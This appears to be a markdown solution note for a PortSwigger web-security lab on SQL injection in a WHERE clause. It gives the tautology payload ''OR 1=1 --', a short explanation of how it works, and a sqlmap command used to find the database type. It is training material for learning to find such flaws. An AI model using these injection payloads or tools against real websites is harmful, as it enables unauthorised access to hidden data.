## APPRENTICE

<details>
<summary>

### - lab: SQL injection vulnerability in WHERE clause allowing [retrieval of hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data)

</summary>

***This lab contains a SQL injection vulnerability in the product category filter. When the<br>user selects a category, the application carries out a SQL query like the following:<br>
`SELECT * FROM products WHERE category = 'Gifts' AND released = 1`<br>
To solve the lab, perform a SQL injection attack that causes the application to display one<br>or more unreleased products***

- Solution
    ```sql
    'OR 1=1 --
    ```

- NOTE<br>
    Modify the `category` parameter, giving it the truthy value.
    <br>Single quote **'** escapes the quotes and -- adds comments after anything else!
    <br>`sqlmap -u <URL> --batch` revealed that the DBMS was PostgreSQL.
</details>

## PRACTITIONER
